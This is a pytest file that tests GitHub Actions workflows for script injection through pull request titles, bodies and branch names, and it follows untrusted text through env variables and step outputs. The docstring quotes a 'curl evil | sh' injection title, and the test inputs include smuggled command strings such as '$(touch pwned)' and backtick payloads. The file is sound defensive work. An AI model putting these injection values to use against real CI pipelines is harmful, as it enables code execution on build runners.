"""
ST-68 (EPIC-05, v9.22, BLG-SEC-54): no workflow pastes text that a pull request's
author chooses into a script.

GitHub replaces `${{ ... }}` before the script starts, so a title such as
`"; curl evil | sh; "` pasted into `run:` is run as a command, and an ordinary title
with double quotes breaks the check. Such text must go through `env:` and be read as
a quoted variable.

The check reads `run:` blocks and actions/github-script's `script:`, in workflows and
in .github/actions. It sees the event fields directly, and follows them through env
names, step outputs and job outputs. It does not see text fetched by a command (`gh pr
view`) or read from a file, nor `inputs.*`, which only people with write access can set.
"""
import re
import subprocess
from pathlib import Path

import pytest
import yaml

ROOT = Path(__file__).resolve().parents[1]
FILES = sorted([*(ROOT / ".github" / "workflows").glob("*.y*ml"), *(ROOT / ".github" / "actions").glob("*/action.y*ml")])

EXPRESSION = re.compile(r"\$\{\{(.*?)\}\}", re.S)
# What a person outside the repository can choose: titles, bodies, names, messages.
UNTRUSTED = re.compile(
    r"""github\s*\.\s*(?:head_ref|ref_name|ref)\b
      | github\s*\.\s*event\b[\w.\s*\[\]'"-]*?[.\['"](?:title|body|ref|label|message|name|email|page_name|head_branch|display_title|default_branch|description|homepage)\b
      | toJSON\s*\(\s*github\s*(?:\.\s*event\s*(?:\.\s*[\w-]+\s*)*)?\)
      | github\s*\[""",
    re.X | re.I,
)
OUTPUT = re.compile(r"\b(steps|needs|jobs)\s*\.\s*([\w-]+)\s*\.\s*outputs\b")
ENV = re.compile(r"\benv\s*\.\s*(\w+)")


def _jobs(document):
    """{job name: job}; an action's steps count as one job."""
    return {"": document["runs"]} if "runs" in document else document["jobs"]


def pasted_text(document):
    """Each untrusted expression that is pasted into a script. Env names, step outputs
    and job outputs that are given untrusted text are untrusted themselves."""
    tainted = set()

    def bad(text):
        return [e.strip() for e in EXPRESSION.findall(str(text))
                if UNTRUSTED.search(e)
                or any((kind.replace("jobs", "needs"), name) in tainted for kind, name in OUTPUT.findall(e))
                or any(("env", name) in tainted for name in ENV.findall(e))]

    while True:
        before = len(tainted)
        envs = [document.get("env")]
        for name, job in _jobs(document).items():
            envs.append(job.get("env"))
            if bad(job.get("outputs", "")):
                tainted.add(("needs", name))
            for step in job.get("steps", []):
                envs.append(step.get("env"))
                if "id" in step and bad([step.get("run", ""), step.get("env", {}), step.get("with", {})]):
                    tainted.add(("steps", step["id"]))
        for env in envs:
            tainted |= {("env", key) for key, value in (env or {}).items() if bad(value)}
        if len(tainted) == before:
            break

    return [e for job in _jobs(document).values() for step in job.get("steps", [])
            for script in (step.get("run", ""), (step.get("with") or {}).get("script", ""))
            for e in bad(script)]


@pytest.mark.parametrize("path", FILES, ids=lambda p: p.parent.name + "/" + p.name)
def test_no_script_has_pull_request_text_pasted_into_it(path):
    assert pasted_text(yaml.safe_load(path.read_text())) == []


def _workflow(*steps):
    return {"jobs": {"job": {"steps": list(steps)}}}


@pytest.mark.parametrize("expression", [
    "github.event.pull_request.title",
    "github.event.pull_request.body",
    "github.event.pull_request.head.ref",
    "github.head_ref",
    "github.ref_name",
    "github.event.issue.title",
    "github.event.comment.body",
    "github.event.head_commit.message",
    "github.event.commits[0].author.name",
    "github.event.workflow_run.head_branch",
    "github.event['pull_request']['title']",
    "github['event'].pull_request.title",
    "github.event.pull_request.head.repo.default_branch",
    "format('{0}', github.head_ref)",
    "toJSON(github.event.pull_request)",
    "toJSON(github)",
])
def test_the_check_catches_each_form(expression):
    for script in ({"run": f'echo "${{{{ {expression} }}}}"'},
                   {"uses": "actions/github-script@v7", "with": {"script": f"const x = '${{{{{expression}}}}}'"}},
                   {"run": f'echo one\necho "${{{{\n  {expression}\n}}}}"'}):
        assert pasted_text(_workflow(script)), script


def test_the_check_catches_an_output_made_from_the_branch_name():
    detect = {"id": "detect", "env": {"BRANCH": "${{ github.head_ref }}"}, "run": 'echo "c=$BRANCH" >> "$GITHUB_OUTPUT"'}
    use = {"uses": "actions/github-script@v7", "with": {"script": "const c = '${{ steps.detect.outputs.c }}'"}}
    assert pasted_text(_workflow(detect, use)) == ["steps.detect.outputs.c"]


@pytest.mark.parametrize("document", [
    _workflow({"env": {"TITLE": "${{ github.event.pull_request.title }}"}, "run": 'echo "${{ env.TITLE }}"'}),
    {"env": {"B": "${{ github.head_ref }}"}, **_workflow({"run": "echo ${{ env.B }}"})},
    _workflow({"id": "a", "env": {"B": "${{ github.head_ref }}"}, "run": "x"},
              {"id": "b", "env": {"C": "${{ steps.a.outputs.c }}"}, "run": "x"},
              {"run": "echo ${{ steps.b.outputs.c }}"}),
    {"jobs": {"one": {"outputs": {"t": "${{ github.head_ref }}"}, "steps": []},
              "two": {"steps": [{"run": "echo ${{ needs.one.outputs.t }}"}]}}},
])
def test_the_check_follows_the_text_through_env_and_outputs(document):
    assert len(pasted_text(document)) == 1


@pytest.mark.parametrize("step", [
    {"env": {"TITLE": "${{ github.event.pull_request.title }}"}, "run": 'echo "$TITLE"'},
    {"run": 'echo "${{ github.event.pull_request.number }} ${{ github.event.pull_request.head.sha }} ${{ github.sha }}"'},
    {"run": 'echo "${{ steps.count.outputs.total }} ${{ github.repository }} ${{ inputs.seed }}"'},
    {"if": "startsWith(github.head_ref, 'exec/')", "run": "echo ok"},
])
def test_the_check_is_quiet_on_safe_steps(step):
    assert pasted_text(_workflow({"id": "count", "run": "echo total=1"}, step)) == []


# ── The two workflows themselves, run with titles that would break or run ──

NASTY = ['with "double" quotes', "$(touch pwned)", "`touch pwned`", '"; touch pwned; "', "it's $HOME \\ fine"]


def _step(workflow, name):
    document = yaml.safe_load((ROOT / ".github/workflows" / workflow).read_text())
    return next(s for job in _jobs(document).values() for s in job["steps"] if s.get("name") == name)


def _run(step, cwd, **env):
    assert set(env) == set(step["env"])
    output = cwd / "output"
    output.write_text("")
    result = subprocess.run(["bash", "-e", "-c", step["run"]], cwd=cwd, capture_output=True, text=True,
                            env={"PATH": "/usr/bin:/bin", "HOME": "/home/x", "GITHUB_OUTPUT": str(output), **env})
    assert not (cwd / "pwned").exists()
    return result, dict(line.split("=", 1) for line in output.read_text().splitlines())


@pytest.mark.parametrize("text", NASTY)
@pytest.mark.parametrize("prefix,passes", [("[EPIC-05] ", True), ("[GOVERNANCE] ", True), ("[ST-68] ", True), ("", False)])
def test_the_title_check_reads_the_title_as_plain_text(tmp_path, prefix, passes, text):
    step = _step("quality_gate.yml", "Check PR Title for ID")
    result, _ = _run(step, tmp_path, PR_TITLE=prefix + text)
    assert (result.returncode == 0) is passes, result.stderr


@pytest.mark.parametrize("text", NASTY)
def test_the_evidence_check_reads_the_title_as_plain_text(tmp_path, text):
    step = _step("quality_gate.yml", "Verify QA Evidence (EPIC PRs only)")
    (tmp_path / ".claude_current_state.json").write_text('{"active_cycle": "c1"}')
    folder = tmp_path / "claude/cycles/c1"
    folder.mkdir(parents=True)
    result, _ = _run(step, tmp_path, PR_TITLE="[EPIC-05] " + text)
    assert result.returncode == 1 and "qa_evidence_EPIC-05.md" in result.stdout
    (folder / "qa_evidence_EPIC-05.md").write_text("Date: 2026-12-30\n")
    assert _run(step, tmp_path, PR_TITLE="[EPIC-05] " + text)[0].returncode == 0


@pytest.mark.parametrize("text", NASTY)
def test_the_close_reminder_reads_the_title_and_branch_as_plain_text(tmp_path, text):
    step = _step("sprint_close_reminder.yml", "Detect EPIC PR and extract cycle ID")
    result, output = _run(step, tmp_path, TITLE="[EPIC-05] " + text, BRANCH="exec/2026-12-29__release-v9.22/EPIC-05")
    assert result.returncode == 0, result.stderr
    assert output == {"is_epic": "true", "cycle": "2026-12-29__release-v9.22"}
    _, output = _run(step, tmp_path, TITLE="[EPIC-05] x", BRANCH="exec/a$(touch${IFS}pwned)`id`/EPIC-05")
    assert output["cycle"] == "a$(touch${IFS}pwned)`id`"
